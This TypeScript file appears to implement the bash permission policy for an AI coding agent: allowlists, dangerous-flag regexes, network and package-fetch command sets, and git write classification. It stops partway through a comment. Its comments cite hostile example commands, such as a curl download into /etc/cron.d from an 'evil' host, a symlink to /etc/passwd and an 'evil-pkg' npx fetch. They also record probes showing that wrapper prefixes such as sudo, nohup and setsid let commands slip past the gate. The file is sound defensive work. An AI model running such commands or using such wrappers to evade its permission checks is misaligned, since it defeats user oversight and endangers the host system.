import path from "node:path";

// ── Bash command patterns ──

/**
 * The single source of truth for the bash command allowlist.
 *
 * Every entry is allowlisted (`allowedBashCommands` — the full pipeline).
 * An entry WITHOUT an exclusion reason is additionally unconditionally safe
 * (`unconditionallySafeCommands` — the WASM-skip fast path in FastAllowRule).
 * An entry WITH a reason has flag-dependent write/exec behavior or delegates
 * to another command: the fast path must never decide for it, the full
 * pipeline does.
 *
 * Invariant (test/allow-invariant.test.ts): for every unconditionally-safe
 * entry the full pipeline auto-allows a bare invocation — the fast path may
 * never out-run SafetyRule.
 */
type AllowEntry = readonly [cmd: string, whyNotUnconditional?: string];

const ALLOW_TABLE: readonly AllowEntry[] = [
  // Inspection / read-only
  // `stat` — pure metadata display; GNU/BSD stat has no write/exec flags.
  ["find", "-delete / -exec / -fprint* perform writes and exec"],
  ["grep", "no known write/exec flag; kept on the full pipeline (conservative)"],
  ["ls"], ["cat"], ["head"], ["tail"], ["wc"], ["file"], ["stat"],
  ["sort", "-o / --output truncates or writes files"],
  ["uniq"], ["cut"], ["tr"], ["diff"],
  ["rg", "--pre executes a command per file"],
  ["fd", "-x / --exec executes a command per result"],
  // JSON querying (stdout only — no file writes, no exec capability;
  // output redirection is shell-level and flagged by the redirect checks)
  ["jq"],
  ["tac"], ["rev"], ["nl"], ["fold"], ["expand"], ["unexpand"], ["fmt"],
  ["join"], ["comm"], ["paste"], ["column"], ["seq"],
  // Text transform (safe stdout — guarded by dangerous flag checks)
  ["sed", "-i edits files in place"],
  ["awk", "-i inplace rewrites files; the program body can run commands (system, CMD | getline), read files (getline < F) and write them (print > F); -f takes the program from a file — ToolEvaluator guards every form"],
  ["perl", "program body runs arbitrary code (-i in-place edits) — ToolEvaluator flags every invocation"],
  // Hashing / binary inspection
  ["md5sum"], ["sha1sum"], ["sha256sum"], ["sha512sum"], ["cksum"],
  ["hexdump"], ["od"], ["strings"],
  // Strings / formatting
  // `read` — stdin-only shell builtin (no file access, no exec); keeps
  // `while read -r x; do …; done` loops from prompting on the builtin itself.
  ["echo"], ["printf"], ["basename"], ["dirname"], ["realpath"], ["readlink"],
  ["test"], ["true"], ["false"], ["read"],
  // `continue` / `break` — loop-control builtins: no args, no file access, no
  // exec. They were absent, so any loop body using them prompted on the
  // builtin alone (`for d in a b; do [ -f "$d" ] || continue; done`).
  ["continue"], ["break"],
  // System info (read-only, no file side effects)
  // NOTE: `printenv` is not in the table at all — with args it prints env
  // vars (often secrets: OPENAI_API_KEY) into the transcript; bare it dumps
  // ALL environment variables.
  ["pwd"], ["cd"], ["date"], ["whoami"], ["id"], ["uname"], ["hostname"],
  ["groups"], ["uptime"], ["tty"], ["tput"],
  // Disk / process inspection (read-only)
  ["df"], ["du"], ["free"], ["ps"], ["pgrep"], ["pidof"],
  ["ss", "-K / --kill forcibly closes sockets"],
  ["nvidia-smi", "mutating GPU flags (-pm/-pl/-r/-c/-lgc/-mig/--gpu-reset)"],
  // Command lookup
  ["which"],
  ["command", "-p runs the named command (command -p rm)"],
  ["type"], ["hash"], ["whence"],
  // Git (guarded by dangerous subcommand checks)
  ["git", "subcommands write/execute (push --force, reset --hard, clean -fd, …)"],
  // Tmux (guarded by dangerous subcommand checks)
  ["tmux", "send-keys / new-session can inject keystrokes or run shells"],
  // File/dir creation (writes — guarded by the no-redirect check)
  ["mkdir", "creates directories (write)"],
  ["touch", "creates files / updates mtimes (write)"],
  ["mktemp", "creates files (write)"],
  // Calculator
  ["bc"], ["expr"], ["factor"], ["yes"],
  // Process control (no fs/net/exec — a pure wait)
  ["sleep", "kept on the full pipeline (conservative)"],
  // Wrapper commands (guarded by isWrapperRunningWrite check)
  ["xargs", "delegates to an inner command (xargs rm)"],
  ["watch", "delegates to an inner command"],
  ["timeout", "delegates to an inner command (timeout rm)"],
  ["parallel", "delegates to an inner command"],
  ["nice", "delegates to an inner command"],
];

/** O(1) first-word allowlist — pre-built from the table. */
const allowedBashCommands = new Set(ALLOW_TABLE.map(([cmd]) => cmd));

/**
 * Unconditionally-safe subset: table entries without an exclusion reason.
 * Used for the fast pre-check that skips tree-sitter parsing (FastAllowRule).
 */
export const unconditionallySafeCommands = new Set(
  ALLOW_TABLE.filter((entry) => entry[1] === undefined).map(([cmd]) => cmd),
);

/** Commands whose arguments include file/dir paths. */
export const pathAwareCommands = new Set([
  // Inspection / read
  "ls", "cat", "head", "tail", "wc", "file", "stat", "touch",
  "tac", "rev", "nl", "fold", "expand", "unexpand", "fmt",
  "join", "comm", "paste", "column", "split", "shuf",
  "du", "df",
  "rg", "fd", "jq",
  // Hashing / binary
  "md5sum", "sha1sum", "sha256sum", "sha512sum", "cksum",
  "xxd", "hexdump", "od", "strings",
  // File/dir ops
  "mkdir", "rm", "cp", "mv", "chmod", "chown", "mktemp",
  // Dir/file ops the write bar (G3) must be able to name: without them the
  // operands are never minted, so a signature grant covered a write the user
  // never saw (`truncate -s 0 ~/Downloads/x`, `ln -s /etc/passwd ~/l`).
  "rmdir", "unlink", "truncate", "ln", "install",
  "find", "grep", "diff", "patch",
  // `cd` is NOT path-aware: a cd performs no file access — it is navigation,
  // modeled by the effective-cwd state machine (analysis/cwd-tracking.ts).
  // Credential checks see `cd ~/.s?sh` via the raw-text scan regardless; the
  // base a cd leaves for later segments is flagged by baseAccessPath.
  "pushd", "popd",
  "tar", "zip", "unzip", "gzip", "gunzip",
  "python", "python3", "node", "ruby", "perl", "php",
  "tsx", "bun", "deno", "vite-node",
  "sed", "awk", "sort", "uniq", "cut", "tr", "tee",
  "xargs", "watch", "timeout",
  "source", ".",
  "pip", "npm", "yarn", "cargo", "go",
  "uv",
  // `curl`/`wget` belong here for the D-a fetch half: a fetched file is a
  // WRITE the bar has to be able to name, or making fetch judgeable would open
  // `curl -o /etc/cron.d/x https://evil/y` (today that command is stopped only
  // by the egress bar, so its write target was never minted). URL operands are
  // never minted as paths (URL_PATTERN screen in analysis/bash-parser.ts), so
  // this adds no path noise for the destination itself.
  "curl", "wget",
]);

/** Flags on `find` that make it dangerous (excluding -exec which depends on the subcommand). */
export const dangerousFindFlags = /(?<![\w./-])-(?:delete|truncate|fprint|fprintf|fls)\b/;

/**
 * Flags that make `sed` dangerous (in-place editing). `-i` may carry a backup
 * suffix (the characters right after `i`: `-in`, `-i.bak`, `-i~`, `-i_bak`):
 * there is no "next-line" flag, so any short cluster containing `i` before an
 * inline-value `-e`/`-f` is in-place (incl. uppercase `-E` in `-Ei`).
 *
 * The lookbehind restricts the match to a real flag token (preceded by
 * whitespace or start of context). Unanchored, a mid-word dash inside a path
 * is misread as a flag: `agent-session.ts` matched `-[a-z]*i[a-z]*\.ts`
 * (the "i" in "session") and flagged read-only `sed -n` as in-place.
 * Long form only allows the valid GNU sed spellings `--in-place` / `--in-place=suffix`.
 */
export const dangerousSedFlags = /(?<![\w./-])-[a-bd-gj-zA-Z]*i[^\s/]*(?:\s|$)|(?<![\w./-])--in-place(?:=|\s|$)/;

/** Flags that make `perl` dangerous (in-place editing via -i, optional suffix). */
export const dangerousPerlFlags = /(?<![\w./-])-[a-bd-zA-Z]*i[^\s/]*(?:\s|$)/;

/** The awk family: one program-vs-file grammar under three program names. Only
 *  plain `awk` is on the allow table; the guard covers every spelling so a
 *  grant for one cannot cover a form the others would also accept. */
export const awkVariants = new Set(["awk", "gawk", "mawk"]);

/**
 * Flags that make `awk` dangerous (gawk's in-place extension). The extension is
 * named in a SEPARATE token (`-i inplace`) or spelled long (`--in-place`,
 * `--in-place=inplace`); bare `-i` is gawk's `--include`, which loads a library
 * FILE and is caught by the program-file rule instead. The lookbehind keeps a
 * `-i` inside a path or a program string out of the match (see dangerousSedFlags
 * for the same trap).
 */
export const dangerousAwkFlags = /(?<![\w./-])-i\s+inplace\b|(?<![\w./-])--in-place\b/;

/** Command + subcommand pairs that are always safe (read-only, no side effects). */
// Note: cargo check/clippy/doc are deliberately omitted — all three compile and
// run build.rs scripts and procedural macros (and can fetch crates without --offline).
const allowedBashSubcommands = new Set([
  "npm ls", "npm view", "npm info",
  "yarn ls", "yarn info",
  "pnpm ls",
  "tsc",
]);

/** Check if a first word matches the static allowlist (O(1)). */
export function isAllowedCommand(firstWord: string): boolean {
  return allowedBashCommands.has(firstWord);
}

/**
 * Check if a segment is a safe command+subcommand pair (or safe standalone command).
 * e.g. "npm test -- --coverage" → "npm test" → match.
 *      "tsc" → match (standalone).
 *      "tsc --noEmit" → match (standalone + flags).
 */
export function isSafeSubcommand(segment: string): boolean {
  const tokens = segment.trim().split(/\s+/);
  const cmd = path.basename(tokens[0].toLowerCase());

  // Standalone command in allowlist (e.g. "tsc", "tsc --noEmit")
  if (allowedBashSubcommands.has(cmd)) {
    // If there's a second token and it's not a flag, it's a subcommand — require exact match
    if (tokens.length >= 2 && !tokens[1].startsWith("-")) {
      return allowedBashSubcommands.has(`${cmd} ${tokens[1].toLowerCase()}`);
    }
    return true;
  }

  // Command + subcommand pair (e.g. "npm test")
  if (tokens.length >= 2) {
    const sub = tokens[1].toLowerCase();
    return allowedBashSubcommands.has(`${cmd} ${sub}`);
  }

  return false;
}

/** Wrapper commands that delegate to another command (xargs sed -i, timeout rm, etc.).
 * `sudo` belongs here for the same reason `env` does: it sets credentials and
 * execs the rest, so every consumer keyed on "what does this segment run" must
 * see past it — without it the pattern tables never saw `sudo mkfs` and an
 * absolute bar could be stepped over by prefixing it (found by the D-b probe
 * 2026-10-19; the operator's caveat: in a non-interactive shell `sudo` usually
 * dies on the missing password, so the shapes that matter are NOPASSWD rules
 * and cached credentials).
 * `nohup` and `setsid` change how long the process lives and which session it
 * belongs to — never what it runs, so the inner command is the whole
 * operation. Missing here made the ENTIRE segment invisible to every verb-
 * keyed check: `setsid nohup sh job.sh` carried no risk reason at all (not
 * even nohup's own danger) and named no executed script, while `timeout 60
 * nohup sh job.sh` reported both (2026-10-28 decisions.jsonl: a detached
 * launch that stopped the model backend reached the judge with `script: null`
 * and the floor's only reason was its ungrantable-form stop).
 * Still absent, deliberately unmeasured so far: `time`, `doas`, `pkexec`,
 * `unshare`, `chrt`, `taskset` — same class, open residual (see the note at
 * gate/dspa-gate.ts about a wrapper outside this set). */
export const wrapperCommands = new Set([
  "xargs", "watch", "timeout", "parallel", "env", "nice", "ionice", "stdbuf", "sudo",
  "nohup", "setsid",
  // `time` runs the command in-process and passes its argv through. Without
  // it the whole scan lost the payload: `time python3 tools/build.py` named no
  // script (2026-11-29 ledger probe), while the same run without `time` did.
  "time",
]);

/** Shell interpreters used by find -exec and similar constructs. */
export const SHELL_INTERPRETERS = new Set(["bash", "sh", "zsh", "fish", "dash", "ksh", "csh", "tcsh"]);

/** Script interpreters that execute arbitrary code (treated as write-capable). */
export const SCRIPT_INTERPRETERS = new Set([
  "python", "python3", "python2", "py",
  "node", "nodejs",
  "ruby", "rb",
  "perl", "php", "lua",
  "deno", "bun", "julia", "r",
  "go run", "rustc",
]);

/** Package manager commands that use subcommands (npm install, cargo check, etc.). */
export const PACKAGE_MANAGERS = new Set(["npm", "yarn", "pnpm", "npx", "cargo", "pip", "pip3", "uv", "go", "bun"]);

/**
 * First words that open a network connection — or fetch remote content that
 * can execute (package managers), or deploy (container/cloud CLIs). ONE
 * definition: the /dspa hard gate uses it to keep auto-allow offline, and the
 * judge packet uses it for the network line. They must not drift — a command
 * the gate calls network egress must not be annotated "network: none" in the
 * packet the judge sees.
 */
export const NETWORK_COMMANDS = new Set([
  "curl", "wget", "nc", "ncat", "ssh", "scp", "sftp", "ftp", "rsync",
  // package managers: install = fetch + execute (postinstall/build scripts)
  "npm", "npx", "pnpm", "yarn", "bun", "pip", "pip3", "uv",
  // container + cloud CLIs: pull/deploy surface
  "docker", "podman", "kubectl", "aws", "gcloud", "az",
]);

// ── D10: fetchable package run forms (docs/dspa-redesign.md) ──

/**
 * Run forms that may FETCH the package on cache miss — the same fetch class
 * the floor stops for fetch forms (arbitrary postinstall execution). Keyed by
 * first word; "all" = bare form (`npx <pkg>`), else the subcommand set
 * (`npm exec`, `pnpm dlx`, …). LOCAL run forms (`npm run`, `uv run`,
 * `bun <script>`) are deliberately absent — they execute repo-visible code
 * the judge already sees and are never trust-gated.
 *
 * ONE definition: the dspa floor (untrusted-package stop) and the bash
 * policy (trusted-package auto-allow) must not drift.
 */
export const FETCH_PKG_FORMS: Record<string, ReadonlySet<string> | "all"> = {
  npx: "all",
  uvx: "all",
  bunx: "all",
  npm: new Set(["exec", "x"]),
  pnpm: new Set(["dlx", "exec", "x"]),
  yarn: new Set(["dlx", "x"]),
  uv: new Set(["x"]),
  bun: new Set(["x"]),
};

/**
 * Flags whose VALUE is the package the run form fetches and executes
 * (`npx -p pkg cmd`, `npx --package=pkg cmd`, `uvx --from pkg cmd`,
 * `npm exec -p pkg -- cmd`). Per family, because one short flag means two
 * things: for the uv family `-p` is `--python` (an interpreter, answered by
 * UV_VALUE_FLAGS below and vetted in config/trusted-scripts), so it selects
 * no package there. Skipping these flags was the G7 hole: `npx --package=evil-pkg tsc`
 * installed evil-pkg while package trust vouched for `tsc` — a grant for a
 * package the command never fetched.
 */
const FETCH_PKG_SELECT: Record<string, ReadonlySet<string>> = {
  npx: new Set(["-p", "--package"]),
  npm: new Set(["-p", "--package"]),
  pnpm: new Set(["-p", "--package"]),
  yarn: new Set(["-p", "--package"]),
  bunx: new Set(["--package"]),
  bun: new Set(["--package"]),
  uvx: new Set(["--from"]),
  uv: new Set(["--from"]),
};

/**
 * uv's run-form options that TAKE A VALUE — arity only, not a verdict on what
 * they allow. Every option of `uv run`/`uvx` whose help line carries a value
 * placeholder (uv 0.13.x, all 83 options; `--from` is absent here because it
 * belongs to `uv tool run` and is a package-select flag above).
 *
 * ONE table, three consumers: the fetch-form package scan (`uvx --python 3.12
 * tsc` named `3.12` as the fetched package when the value was read as the
 * command word), the script-operand scan (`uv run --color never python3 s.py`
 * named `never` as the payload, so the trusted-script umbrella vanished), and
 * uv's own option walk in config/trusted-scripts. Guessing arity per site is
 * how those two prompts came to be wrong.
 */
export const UV_VALUE_FLAGS: ReadonlySet<string> = new Set([
  "-C", "-P", "-f", "-i", "-p", "-w",
  "--with", "--color", "--extra", "--group", "--index", "--python", "--package",
  "--project", "--env-file", "--no-extra", "--no-group", "--cache-dir",
  "--directory", "--index-url", "--link-mode", "--find-links", "--only-group",
  "--prerelease", "--resolution", "--config-file", "--default-index",
  "--exclude-newer", "--fork-strategy", "--upgrade-group", "--with-editable",
  "--config-setting", "--index-strategy", "--extra-index-url", "--python-platform",
  "--refresh-package", "--upgrade-package", "--keyring-provider",
  "--no-build-package", "--no-binary-package", "--reinstall-package",
  "--with-requirements", "--no-sources-package", "--prerelease-package",
  "--allow-insecure-host", "--no-editable-package", "--exclude-newer-package",
  "--config-settings-package", "--no-build-isolation-package",
]);

/** A select-flag value no grant can name: an expansion or a glob char. */
const OPAQUE_PKG_VALUE_RE = /[$`*?{]/;

/** What a fetchable run form fetches (see fetchFormScan). */
export interface FetchFormScan {
  /**
   * Every package the form fetches, verbatim (case-sensitive trust keys),
   * command order. With a select flag the trailing word is a command run from
   * INSIDE those packages, not a package of its own
   * (`npx -p typescript tsc` fetches typescript and runs its tsc).
   */
  pkgs: string[];
  /**
   * A select flag whose value the shell decides at run time (`-p "$PKG"`, an
   * unquoted glob), or a select flag with no value token. Nothing can be
   * vouched for it, so the form fails closed: no package trust covers it.
   */
  opaque: boolean;
}

/** Strip a `@version` pin (`tsc@5.0.0` → `tsc`); keeps scoped `@scope/name`. */
export function stripPkgVersion(pkg: string): string {
  const at = pkg.lastIndexOf("@");
  return at > 0 ? pkg.slice(0, at) : pkg;
}

/**
 * The one family whose OWN options keep being parsed after the first
 * positional word. npm's CLI doc for `npx`: "When run via the `npx` binary,
 * all flags and options must be set prior to any positional arguments" — a
 * flag after the package/command word is an argument of the executed command,
 * which is why `npx tsc --noEmit -p tsconfig.json` passes `-p tsconfig.json`
 * to tsc and fetches only `tsc`. `npm exec` is the documented exception ("a
 * double-hyphen `--` flag can be used to suppress npm's parsing of switches",
 * and `npm exec foo bar --package=@npmcli/foo` still resolves BOTH), so the
 * select-flag scan keeps running there — naming an unmodelled position rather
 * than guessing it (G7: `npm exec foo --package=evil`).
 */
const OPTS_AFTER_POSITIONAL = new Set(["npm"]);

/**
 * The packages a fetchable run form fetches, or null: not a fetch form, a
 * local form (`npm run …`), or no package token at all. Flags are skipped
 * EXCEPT the package-select flags, whose values ARE the fetch set; `K=V` env
 * prefixes are skipped and version pins stripped so trust keys are bare
 * package names. Only TOP-LEVEL segments are checked (indirection like
 * `out=$(npx foo)` stays judge-only by design).
 *
 * The scan ends where the runner's own options end: at the first positional
 * word for every family but `npm` (`OPTS_AFTER_POSITIONAL`), so a
 * package-select flag belonging to the fetched command names nothing.
 *
 * The package token is kept VERBATIM as the trust key: npm scoped names are
 * case-sensitive (`@org/tool` and `@Org/Tool` are different packages), so a
 * trust grant for one must not cover the other. Lowercasing is used only to
 * match the SUBCOMMAND of set forms (`npm run` vs `npm RUN` — git/npm treat
 * subcommands case-insensitively in practice, and the set is lowercase).
 */
export function fetchFormScan(first: string, words: string[]): FetchFormScan | null {
  const forms = FETCH_PKG_FORMS[first];
  if (!forms) return null;
  const select = FETCH_PKG_SELECT[first];
  // For the uv family the option arity is known, so an option's VALUE is
  // never the command word; other families' options are not modelled and fail
  // closed by being named as the package (`npx --cache /tmp/c tsc`).
  const arity = first === "uv" || first === "uvx" ? UV_VALUE_FLAGS : undefined;
  const setForms = forms === "all" ? null : forms;
  const pkgs: string[] = [];
  let opaque = false;
  // Set forms (`npm exec`) name their subcommand before the package; "all"
  // forms (`npx`) put the package first.
  let subSeen = forms === "all";
  let cmdWord: string | undefined;
  // A select flag appearing AFTER the positional word: for `npm exec` that adds
  // a fetched package on top of the positional (which had already resolved as
  // the package spec), so the positional joins the set too.
  let selectAfterPositional = false;
  let dashDash = false;
  for (let i = 1; i < words.length; i++) {
    const w = words[i];
    if (cmdWord !== undefined && !OPTS_AFTER_POSITIONAL.has(first)) break;
    if (/^[A-Za-z_][A-Za-z0-9_]*=/.test(w)) continue;
    if (w === "--") {
      // After `--` everything, options included, is the command's argv.
      dashDash = true;
      continue;
    }
    if (w.startsWith("-")) {
      if (dashDash) continue;
      const eq = w.indexOf("=");
      // Short flags are case-sensitive (`uvx -P` is not `-p`); long ones fold.
      const flag = eq === -1 ? w : w.slice(0, eq);
      const name = flag.startsWith("--") ? flag.toLowerCase() : flag;
      if (!select?.has(name)) {
        // A value-taking option's operand belongs to the option; an attached
        // value (`--python=3.12`) has no operand token to skip.
        if (arity?.has(name) && eq === -1) i++;
        continue;
      }
      const v = eq === -1 ? words[++i] : w.slice(eq + 1);
      if (cmdWord !== undefined) selectAfterPositional = true;
      // No value at all (end of command, or the next token is another flag):
      // nothing is selected, and nothing can be vouched for it.
      if (v === undefined || v.startsWith("-") || OPAQUE_PKG_VALUE_RE.test(v)) opaque = true;
      else pkgs.push(stripPkgVersion(v));
      continue;
    }
    if (!subSeen) {
      // `uv tool run` is uvx's two-word spelling — the set is per word, so the
      // pair is matched here (unmatched, the form named no package at all).
      if (first === "uv" && w === "tool" && words[i + 1]?.toLowerCase() === "run") {
        i++;
        subSeen = true;
        continue;
      }
      if (setForms && !setForms.has(w.toLowerCase())) return null; // a local form, never gated
      subSeen = true;
      continue;
    }
    if (cmdWord === undefined) cmdWord = w;
  }
  if (cmdWord !== undefined && (pkgs.length === 0 || selectAfterPositional)) {
    pkgs.unshift(stripPkgVersion(cmdWord));
  }
  if (pkgs.length === 0 && !opaque) return null;
  return { pkgs, opaque };
}


/** Leading inline env-assignment prefix (`FOO=bar cmd`) on raw words.
 *  One pair of surrounding quotes is ignored (`"FOO=bar" cmd` is the same). */
const ENV_PREFIX_RE = /^[A-Za-z_][A-Za-z0-9_]*=/;

function stripQuotes(w: string): string {
  return w.length >= 2 && ((w[0] === '"' && w.endsWith('"')) || (w[0] === "'" && w.endsWith("'")))
    ? w.slice(1, -1)
    : w;
}

/** Index of the first non-env-assignment word (0 when none lead). */
export function skipEnvPrefixes(words: string[]): number {
  let i = 0;
  while (i < words.length && ENV_PREFIX_RE.test(stripQuotes(words[i]))) i++;
  return i;
}

/** Git global flags that may precede the subcommand. Single definition —
 *  used by the risk layer (segment-helpers parseGitSubcommand) and both
 *  network-egress collectors below. */
export const GIT_GLOBAL_FLAGS = new Set(["-c", "-C", "--git-dir", "--work-tree", "--no-pager", "-p", "--paginate", "--no-replace-objects", "--literal-pathspec", "--no-optional-locks", "--bare", "--help"]);

/**
 * The git remote subcommand a segment names, or null: not git, env prefixes
 * skipped, and the subcommand resolved PAST global flags (`git -C dir push`
 * → push — the -C value is a location, not the subcommand). Raw words (no
 * re-tokenization): both network-egress collectors call this on their own
 * segment split, so the two stay in sync.
 */
export function gitNetworkSubcommand(words: string[]): string | null {
  const start = skipEnvPrefixes(words);
  // Quote-aware: the shell strips one pair of surrounding quotes, so
  // `"git" push` and `git "-C" dir push` are egress exactly like their
  // unquoted forms (the floor and the packet annotation share this).
  if (stripQuotes(words[start])?.toLowerCase() !== "git") return null;
  let i = start + 1;
  while (i < words.length) {
    const a = stripQuotes(words[i]);
    if (GIT_GLOBAL_FLAGS.has(a)) {
      // -c/-C and --git-dir/--work-tree consume a value argument.
      if (a === "-c" || a === "-C" || a.startsWith("--git-dir") || a.startsWith("--work-tree")) i++;
      i++;
      continue;
    }
    if (a.startsWith("--") && a.includes("=")) { i++; continue; } // --flag=value
    break;
  }
  if (i >= words.length) return null;
  const sub = stripQuotes(words[i]).toLowerCase();
  return GIT_NETWORK_SUBCOMMANDS.has(sub) ? sub : null;
}

/** git subcommands whose POSITIONAL operands are files they READ — a patch or a
 *  mailbox — while the repository itself is what they change (`GIT_REPO_WRITE_
 *  SUBCOMMANDS` says that part). Every option of theirs carries its value
 *  inline (`-p2`, `--directory=DIR`), so nothing else competes for the slot. */
export const GIT_PATCH_OPERAND_SUBCOMMANDS = new Set(["apply", "am"]);

/** Subcommands whose POSITIONAL operand is a folder they CREATE — the opposite
 *  role from a read operand, so it must not join the patch-operand set. `git
 *  init DIR` builds `DIR/.git`. */
export const GIT_WRITE_OPERAND_SUBCOMMANDS = new Set(["init"]);

/** The flags naming the REPOSITORY a git command acts on. */
export const GIT_REPO_FLAGS = new Set(["-C", "--work-tree", "--git-dir"]);

/**
 * Every subcommand that CHANGES the repository it acts on — its working tree,
 * its refs, or its object database. This is what makes the directory a git
 * command names with `-C`/`--git-dir`/`--work-tree` a WRITE rather than a read,
 * and what marks the shell's cwd as written when nothing names a place
 * (`cd repo && git checkout -- .` has no token to mint).
 *
 * The boundary is the repository's own state, not the size of the change:
 * `git commit` rewrites `.git/objects` and a ref as surely as `git clean -fd`
 * erases a working tree. A bar that saw one and not the other would be sorting
 * commands by how destructive they look instead of by where they write — and it
 * measured badly (2026-11-29, the /dspa floor with a read-granted repository
 * outside the write bar): `git checkout -- .`, `git restore .`, `git stash drop`,
 * `git branch -D`, `git worktree remove`, `git rm`, `git gc --prune=now` and
 * `git reflog expire` all passed the floor with an EMPTY write set, so the judge
 * weighed them with no location at all, and `git checkout main` / `git stash push`
 * / `git reset HEAD~1` auto-allowed without ever reaching a judge. `apply`/`am`/
 * `init` already minted the repository as a write, so the old cut was not even
 * consistent about mutating verbs.
 *
 * Absent on purpose:
 *  - read-only subcommands (status, log, diff, show, grep, blame, ls-*, rev-*,
 *    cat-file, describe, merge-base, check-*, fsck, verify-*, …);
 *  - the verbs whose output is a file the command STATES, not the repository
 *    (`archive -o`, `format-patch`, `bundle create` — that operand carries it);
 *  - anything unknown: analysis/write-roles' closed world — a verb with no entry
 *    mints nothing, it does not mint a guess.
 * Subcommands that mutate only behind a word or a flag are listed here and
 * decided by `gitSubcommandWritesRepo`.
 */
export const GIT_REPO_WRITE_SUBCOMMANDS = new Set([
  "add", "am", "apply", "bisect", "branch", "cherry-pick", "checkout", "clean",
  "clone", "commit", "config", "fetch", "filter-branch", "gc", "init", "maintenance",
  "merge", "mv", "notes", "prune", "prune-packed", "pull", "push", "rebase", "reflog",
  "remote", "repack", "replace", "restore", "revert", "reset", "rm", "stage", "stash",
  "submodule", "switch", "symbolic-ref", "tag", "update-index", "update-ref", "worktree",
]);

/** The reporting half of the mixed verbs: `git stash list` reports, `git stash
 *  drop` destroys. `git stash branch` belongs on the changing side (it creates a
 *  branch and drops the stash), so only these words report. */
const GIT_LISTING_SUBSUB: Record<string, Set<string>> = {
  stash: new Set(["list", "show"]),
  reflog: new Set(["show", "exists"]),
  worktree: new Set(["list", "status"]),
  remote: new Set(["show", "get-url"]),
  bisect: new Set(["log", "view", "visualize"]),
  submodule: new Set(["status", "list"]),
};

/** For these verbs, a MISSING sub-word is the reporting form too
 *  (`git worktree` lists worktrees, `git remote` lists remotes). */
const GIT_BARE_IS_LISTING = new Set(["reflog", "worktree", "remote", "bisect", "submodule"]);

/** A remote source (`https://…`, `git://…`, `user@host:path`) — not a local
 *  read, so never a location question. Owned here so the clone operand role and
 *  the risk evaluator ask the same question. */
export const GIT_REMOTE_SOURCE_RE = /^[A-Za-z][A-Za-z0-9+.-]*:\/\/|^[^/]+@[^/]+:/;

/** `git branch`/`tag` queries vs changes. A listing flag answers "what is there";
 *  a change flag moves or removes something; a bare positional NAME creates
 *  (`git branch x`, `git tag v1`), so it decides only when no query flag speaks.
 *  `git tag -v v1` VERIFIES a signature and `git branch -v` lists with SHAs: both
 *  read. `git branch -u <upstream>` SETS upstream — `-u` is a change for branch
 *  and has no reading as a query. */
const REF_QUERY_FLAGS = new Set([
  "-l", "--list", "-a", "--all", "-r", "--remotes", "-v", "-vv", "--no-merged",
  "--contains", "--no-contains", "--merged", "--points-at", "-i", "--ignore-case",
]);
const BRANCH_CHANGE_FLAGS = new Set([
  "-d", "-D", "-m", "-M", "-c", "-C", "--delete", "--move", "--rename", "--copy", "--clone",
  "-u", "--set-upstream", "--unset-upstream", "--track", "-f", "--force",
]);

/** `git config` reads with these, and writes a file the command does NOT keep in
 *  the repository with these (`--global` is `~/.gitconfig`, `--file` is a place
 *  the operand names) — so neither mints the repository. */
const CONFIG_QUERY_FLAGS = new Set(["-l", "--list", "--get", "--get-all", "--get-regexp", "--get-color", "--get-colorbool"]);
const CONFIG_OTHER_FILE_FLAGS = new Set(["--global", "--system", "-f", "--file", "--blob"]);

/** The unambiguous dry run. The short `-n` is deliberately NOT read as one across
 *  the table — it is `--no-tags` for fetch and `--include` elsewhere, and reading
 *  it as a dry run would leave a real write unminted. `git clean` is the one
 *  verb whose `-n` has a single meaning, and its absolute bar already tests the
 *  same shape (analysis/segment-helpers' GIT_DRY_RUN_RE — the two must not drift).
 *  Inlined rather than imported: segment-helpers imports this module. */
const GIT_CLEAN_DRY_RUN_RE = /^-[a-zA-Z]*n[a-zA-Z]*$/;

/**
 * Does `sub` change the repository, given the arguments that follow it? The
 * table above answers the verb; this answers the verbs whose mutation depends on
 * a word or a flag. `args` is the subcommand's own argument list (everything
 * AFTER the subcommand word), raw as the shell wrote it, so a quoted operand is
 * stripped here.
 */
export function gitSubcommandWritesRepo(sub: string, args: string[]): boolean {
  if (!GIT_REPO_WRITE_SUBCOMMANDS.has(sub)) return false;
  if (args.some((a) => a === "--dry-run")) return false;
  if (sub === "clean" && args.some((a) => GIT_CLEAN_DRY_RUN_RE.test(stripQuotes(a)))) return false;

  const words = args.map((a) => stripQuotes(a));
  const flags = words.filter((a) => a.startsWith("-"));
  const positionals = words.filter((a) => !a.startsWith("-"));
  const subsub = (positionals[0] ?? "").toLowerCase();

  switch (sub) {
    case "stash":
    case "reflog":
    case "worktree":
    case "remote":
    case "bisect":
    case "submodule": {
      if (positionals.length === 0) return !GIT_BARE_IS_LISTING.has(sub);
      return !GIT_LISTING_SUBSUB[sub]?.has(subsub);
    }
    case "branch": {
      if (flags.some((f) => BRANCH_CHANGE_FLAGS.has(f))) return true;
      if (flags.some((f) => REF_QUERY_FLAGS.has(f))) return false;
      return positionals.length > 0;
    }
    case "tag": {
      if (flags.includes("-d") || flags.includes("--delete")) return true;
      if (flags.some((f) => REF_QUERY_FLAGS.has(f))) return false;
      return positionals.length > 0;
    }
    case "config": {
      if (flags.some((f) => CONFIG_OTHER_FILE_FLAGS.has(f) || f.startsWith("--file="))) return false;
      if (flags.some((f) => CONFIG_QUERY_FLAGS.has(f))) return false;
      return positionals.length > 0;
    }
    case "clone": {
      // Both spellings change a repository: `clone SRC DIR` writes DIR (minted as
      // a write operand by gitOperandRoles); with no DIR the new folder is built
      // inside the folder the command runs in, so that folder — the base, or the
      // `-C` directory — is what gets written.
      return true;
    }
    default:
      return true;
  }
}

/** Flags whose VALUE a git subcommand reads as a file (`git commit -F msg.txt`). */
const GIT_FILE_READ_FLAGS: Record<string, string[]> = {
  commit: ["-F", "--file", "-t", "--template"],
};

export interface GitOperandRoles {
  /** The subcommand, lowercased. */
  sub: string;
  /** Token index (in `args`) of the value naming the repository: the value
   *  token for `-C DIR`, the flag token for `--work-tree=DIR`. -1 = none. */
  repoIdx: number;
  /** That repository's working tree is what the subcommand rewrites. */
  writesRepo: boolean;
  /** Token indices of files the subcommand reads (a patch, a message). */
  reads: number[];
  /** Token indices of folders the subcommand writes (creates) as operands. */
  writes: number[];
}

/**
 * Classify git's operands by what the SUBCOMMAND does with them.
 *
 * git is not in `pathAwareCommands`, and cannot be: its arguments are
 * revisions and refs (`origin/main`, `HEAD~2`, `feature/x`), so a generic
 * "operands are paths" rule invents locations in the current folder — the same
 * mistake the `..`-anywhere revspec clause was rewritten for (three
 * 2026-10-24 ledger rows). The other half of the omission was worse: with no
 * entry at all, `git apply /var/tmp/x.patch` minted NOTHING — an out-of-folder
